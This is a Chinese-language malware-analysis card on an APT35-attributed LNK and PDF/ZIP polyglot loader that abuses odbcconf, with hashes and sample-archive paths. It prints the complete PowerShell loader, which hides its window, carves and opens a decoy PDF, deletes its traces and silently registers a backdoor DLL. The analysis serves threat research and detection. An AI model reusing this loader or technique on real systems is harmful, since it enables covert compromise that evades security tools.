# [sample] APT 2025-06 伊朗 APT35 三重多态加载器 APT35.PS1（LNK 切出 PDF+ZIP 双面文件 + odbcconf regsvr LOLBin 实样）

* **攻击类型**：APT 定向投递 · 三重多态文件结构（LNK + PDF/ZIP 多态文件）+ 微软签名 LOLBin（`odbcconf /a {regsvr ...}`）DLL 侧载
* **活跃时间与地区**：2025-06-09 首次捕获 · 伊朗关联定向渗透活动 · 单包实样大小 `770` 字节
* **涉事软件与样本**：
  * 原始样本文件名：`APT35.PS1`（`770` 字节，关联上游诱饵快捷方式 `Arda.lnk`、掩护/压缩双面文件 `Arda.pdf` / `osf.zip`、落地目录 `%LocalAppData%\PDFs`）
  * 威胁组织 / 恶意家族：`APT35` / `APT35-TriplePolyglot-OdbcConf`
  * 滥用系统工具（LOLBin）：`PowerShell`、`odbcconf.exe`（`/a {regsvr Wow}`）
  * 样本 SHA-256：`9acff7d8ab658232fbe8d6ca645366532489b57699fca899d7f6376bcd4a868b`
  * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT35-TriplePolyglot-OdbcConf_9acff7d8ab65_9acff7d8ab658232fbe8d6ca645366532489b57699fca899d7f6376bcd4a868b.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT35-TriplePolyglot-OdbcConf_9acff7d8ab658232.ps1`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：多态诱饵快捷方式投递

* **行为序列与强迫交互**：
  1. 伊朗威胁组织 `APT35` 向目标定向投递初始诱饵快捷方式 `Arda.lnk`。
  2. 该 `Arda.lnk` 文件尾部直接拼接嵌入了兼具合法 PDF 头部与 ZIP 归档尾部的双面多态数据块，单份附件同时承载快捷方式触发、前台真实文档展示与二阶段压缩载荷投递三重角色。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体邮件诱饵正文与对话话术（仅见文件名诱饵 `Arda.lnk` 与 `Arda.pdf`）。

#### 阶段 2：LNK 切片提取并前台展示真实 PDF 掩护文档

* **行为序列与强迫交互**：
  1. 受害者双击 `Arda.lnk` 后，隐藏窗口模式（`PowerShell -w 1`）启动 `APT35.PS1`（770 字节）逻辑。
  2. 脚本首先检查当前路径或递归搜索 `%TEMP%` 定位 `Arda.lnk`，将完整二进制读入内存后逐字节搜索 `%PDF` 魔数偏移量，把偏移量之后的数据切分并写入 `Arda.pdf`。
  3. 紧接着调用 `start $pd` 在前台向受害者打开该真实可浏览的 `Arda.pdf` 文档以消除操作异常疑虑，随后执行 `Remove-Item $pdl` 删除初始 `Arda.lnk` 清理入口痕迹。
* **真实诱骗原话 / 界面文案**：原文未披露 `Arda.pdf` 内部展示的具体文档内容与文字。

#### 阶段 3：PDF/ZIP 多态同源复制与解压落地

* **行为序列与强迫交互**：
  1. 在受害者阅读前台 `Arda.pdf` 的同时，脚本在 `%LocalAppData%\PDFs` 下创建隐藏目录（`mkdir $F -f`）。
  2. 脚本利用同一份 `Arda.pdf` 尾部合法 ZIP 归档结构（PDF 阅读器忽略尾部附加数据，ZIP 解压器忽略头部非 ZIP 数据），直接将刚刚打开的 `Arda.pdf` 复制重命名为 `%LocalAppData%\PDFs\osf.zip`，并调用 PowerShell 原生 `Expand-Archive` 解压至 `%LocalAppData%\PDFs\`，随后等待 3 秒并删除临时压缩包 `osf.zip`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体界面文案。

#### 阶段 4：冷门微软签名 LOLBin（`odbcconf`）加载后门 DLL

* **行为序列与强迫交互**：
  1. 为规避安全产品对 `regsvr32.exe`、`rundll32.exe` 等高频 LOLBin 的严格监控，脚本切换当前工作目录至 `%LocalAppData%\PDFs`。
  2. 随后调用微软签发的系统工具 **`odbcconf /a {regsvr Wow}`**，静默注册并加载从 `osf.zip` 解压出的恶意 DLL（`Wow`），完成无独立 EXE 启动的后台驻留与远控植入。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体界面文案。

---

### 真实样本静态逆向与代码对抗特征

1. **脚本结构与纯静默无外链特征**：
   * `APT35.PS1` 实测大小仅 `770` 字节，脚本内部完全不含硬编码网络 URL，二阶段载荷完全依托本地自包含的三重多态文件结构流转，极大降低了网络侧静态规则检出率。
2. **完整 770 字节静态脚本实样**：
   * 以下为本地实样提取的完整 PowerShell 加载逻辑（含 `%PDF` 魔数字节定位、`Arda.pdf` 前台打开、同源复制为 `osf.zip` 解压、`Remove-Item` / `rm` 自清理以及 `odbcconf` LOLBin 调用）：
```powershell
PowerShell  -w 1 $zf='osf.zip';$pd='Arda.pdf';$pdl='Arda.lnk';$E=$ENV:Temp;$F=$env:LocalAppData+'\PDFs';if(-not(Test-Path $pdl)){cd $E;$pdl=(dir -recurse *$pdl)[0].fullname;$pd=$E+'\'+[System.IO.Path]::GetFileNameWithoutExtension($pdl)+'.pdf'}$b=[IO.File]::ReadAllBytes($pdl);function f($ar,$su){foreach($i in 0..($ar.Length-$su.Length)){$fo=$true;foreach($j in 0..($su.Length-1)){if($ar[$i+$j] -ne $su[$j]){$fo=$false;break;}}if($fo){return $i;}}return -1;}$i=f $b ([byte[]][char[]]'%PDF');$nb=$b[$i..$b.Length];$s=[System.IO.FileStream]::new($pd,[System.IO.FileMode]::Create);$s.Write($nb,0,($nb.length));$s.close();start $pd;Remove-Item $pdl;mkdir $F -f;copy $pd $F\$zf;Expand-Archive $F\$zf $F\ -f;cd $F;Start-Sleep -Seconds 3;rm $zf;odbcconf /a `{regsvr Wow`} ;
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无新增独立外部网页全文（本档案基于既有样本分析归档及本地实样静态逆向核验整理）
* **真实下载样本**：
  * MalwareBazaar 样本记录：[9acff7d8ab658232fbe8d6ca645366532489b57699fca899d7f6376bcd4a868b](https://bazaar.abuse.ch/sample/9acff7d8ab658232fbe8d6ca645366532489b57699fca899d7f6376bcd4a868b/)
  * 完整 SHA-256：`9acff7d8ab658232fbe8d6ca645366532489b57699fca899d7f6376bcd4a868b`
  * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT35-TriplePolyglot-OdbcConf_9acff7d8ab65_9acff7d8ab658232fbe8d6ca645366532489b57699fca899d7f6376bcd4a868b.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT35-TriplePolyglot-OdbcConf_9acff7d8ab658232.ps1`
